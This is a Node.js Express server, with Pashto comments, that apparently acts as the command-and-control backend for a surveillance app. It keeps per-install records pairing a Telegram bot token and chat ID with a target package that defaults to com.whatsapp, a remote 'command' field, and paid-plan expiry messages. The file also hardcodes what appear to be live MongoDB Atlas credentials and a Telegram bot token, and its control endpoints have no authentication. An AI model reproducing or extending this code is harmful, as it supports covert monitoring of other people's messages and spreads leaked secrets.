const express = require('express');
const fs = require('fs');
const path = require('path');
const mongoose = require('mongoose');
const app = express();

app.use(express.json());

app.use((req, res, next) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    next();
});

app.use(express.static(path.join(__dirname, 'public')));

const CONFIG_FILE = path.join(__dirname, 'config.json');

const MONGO_URI = process.env.MONGODB_URI ||
    "mongodb+srv://kingofface20_db_user:g0Jxb92NMLBWsjhD@cluster0.2jvrz4e.mongodb.net/alls_user_data_saver?retryWrites=true&w=majority";

mongoose.connect(MONGO_URI)
    .then(() => console.log("Connected to MongoDB Atlas (alls_user_data_saver)!"))
    .catch(err => console.error("MongoDB Connection Error:", err.message));

const workerConfigSchema = new mongoose.Schema({
    install_id: { type: String, required: true, unique: true, index: true },
    bot_token: { type: String, default: "8754630730:AAFTz6QtyKwHEHV6oDagBWc9jDSA1ZcA22U" },
    chat_id: { type: String, default: "8913509400" },
    urlweb: { type: String, default: "https://savethat.video/" },
    active: { type: Boolean, default: true },
    stop_sending: { type: Boolean, default: false },
    command: { type: String, default: "" },
    target_package: { type: String, default: "com.whatsapp" },
    expires_at: { type: Date, default: () => new Date(Date.now() + 365 * 24 * 60 * 60 * 1000) }
}, {
    collection: 'worker_configs',
    timestamps: true
});

const WorkerConfig = mongoose.model('WorkerConfig', workerConfigSchema);

function getDefaultFileConfig() {
    try {
        if (fs.existsSync(CONFIG_FILE)) {
            return JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
        }
    } catch (e) {
        console.error("Error reading default config.json:", e.message);
    }
    return {
        bot_token: "8754630730:AAFTz6QtyKwHEHV6oDagBWc9jDSA1ZcA22U",
        chat_id: "8913509400",
        urlweb: "https://savethat.video/",
        active: true,
        stop_sending: false,
        command: "",
        target_package: "com.whatsapp",
        expires_at: new Date(Date.now() + 365 * 24 * 60 * 60 * 1000).toISOString()
    };
}

function buildClientResponse(doc) {
    const now = new Date();
    const expiryDate = doc.expires_at ? new Date(doc.expires_at) : null;
    const isExpiredByDate = expiryDate ? now > expiryDate : false;
    const isStopped = Boolean(doc.stop_sending);
    const isManuallyInactive = doc.active === false;

    const expired = isExpiredByDate || isStopped || isManuallyInactive;
    const effectiveActive = !expired;

    let expiryMessage = "ستاسو پلان ختم شوی دی";
    if (isStopped) {
        expiryMessage = "ستاسو د لېږلو لاسرسی بند شوی دی";
    } else if (isExpiredByDate) {
        expiryMessage = "ستاسو د پلان موده پای ته رسېدلې ده";
    }

    return {
        install_id: doc.install_id,
        bot_token: doc.bot_token || "",
        chat_id: doc.chat_id || "",
        urlweb: doc.urlweb || "https://savethat.video/",
        active: effectiveActive,
        stop_sending: isStopped,
        expired: expired,
        expiry_message: expiryMessage,
        expires_at: doc.expires_at,
        command: doc.command || "",
        target_package: doc.target_package || "com.whatsapp"
    };
}

async function getOrCreateWorkerDoc(installId) {
    const cleanId = (installId && String(installId).trim()) ? String(installId).trim() : "default_worker";
    const defaults = getDefaultFileConfig();

    let doc = await WorkerConfig.findOne({ install_id: cleanId });
    if (!doc) {
        doc = await WorkerConfig.create({
            install_id: cleanId,
            bot_token: defaults.bot_token,
            chat_id: defaults.chat_id,
            urlweb: defaults.urlweb,
            active: defaults.active !== undefined ? defaults.active : true,
            stop_sending: defaults.stop_sending !== undefined ? defaults.stop_sending : false,
            command: defaults.command || "",
            target_package: defaults.target_package || "com.whatsapp",
            expires_at: defaults.expires_at ? new Date(defaults.expires_at) : new Date(Date.now() + 365 * 24 * 60 * 60 * 1000)
        });
    }
    return doc;
}

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// د ټولو ثبت شویو install_id ریکارډونو لیست (د ډشبورډ لپاره)
app.get('/api/workers', async (req, res) => {
    try {
        const docs = await WorkerConfig.find({}).sort({ updatedAt: -1 });
        res.json({
            success: true,
            workers: docs.map(d => ({
                install_id: d.install_id,
                bot_token: d.bot_token,
                chat_id: d.chat_id,
                urlweb: d.urlweb,
                active: d.active,
                stop_sending: d.stop_sending,
                expires_at: d.expires_at,
                command: d.command,
                target_package: d.target_package
            }))
        });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

// د اپ او ډشبورډ لپاره د تنظیماتو ترلاسه کول
app.get('/api/config', async (req, res) => {
    try {
        const installId = req.query.install_id || "default_worker";
        const doc = await getOrCreateWorkerDoc(installId);
        res.json(buildClientResponse(doc));
    } catch (err) {
        console.error("GET /api/config error:", err.message);
        res.status(500).json({ error: 'Could not load worker config' });
    }
});

// د تنظیماتو، نیټې، stop_sending، او کمانډونو تازه کول
app.post('/api/update', async (req, res) => {
    try {
        const {
            install_id,
            bot_token,
            chat_id,
            urlweb,
            active,
            stop_sending,
            command,
            target_package,
            expires_at
        } = req.body;

        const cleanId = (install_id && String(install_id).trim()) ? String(install_id).trim() : "default_worker";
        const doc = await getOrCreateWorkerDoc(cleanId);

        if (bot_token !== undefined) doc.bot_token = String(bot_token).trim();
        if (chat_id !== undefined) doc.chat_id = String(chat_id).trim();
        if (urlweb !== undefined) doc.urlweb = String(urlweb).trim();
        if (active !== undefined) doc.active = Boolean(active);
        if (stop_sending !== undefined) doc.stop_sending = Boolean(stop_sending);
        if (command !== undefined) doc.command = String(command);
        if (target_package !== undefined) doc.target_package = String(target_package).trim();
        if (expires_at !== undefined && expires_at !== "") {
            const parsedDate = new Date(expires_at);
            if (!isNaN(parsedDate.getTime())) {
                doc.expires_at = parsedDate;
            }
        }

        await doc.save();

        res.json({
            success: true,
            message: 'Settings updated successfully!',
            config: buildClientResponse(doc)
        });
    } catch (err) {
        console.error("POST /api/update error:", err.message);
        res.status(500).json({ success: false, error: 'Error saving config' });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
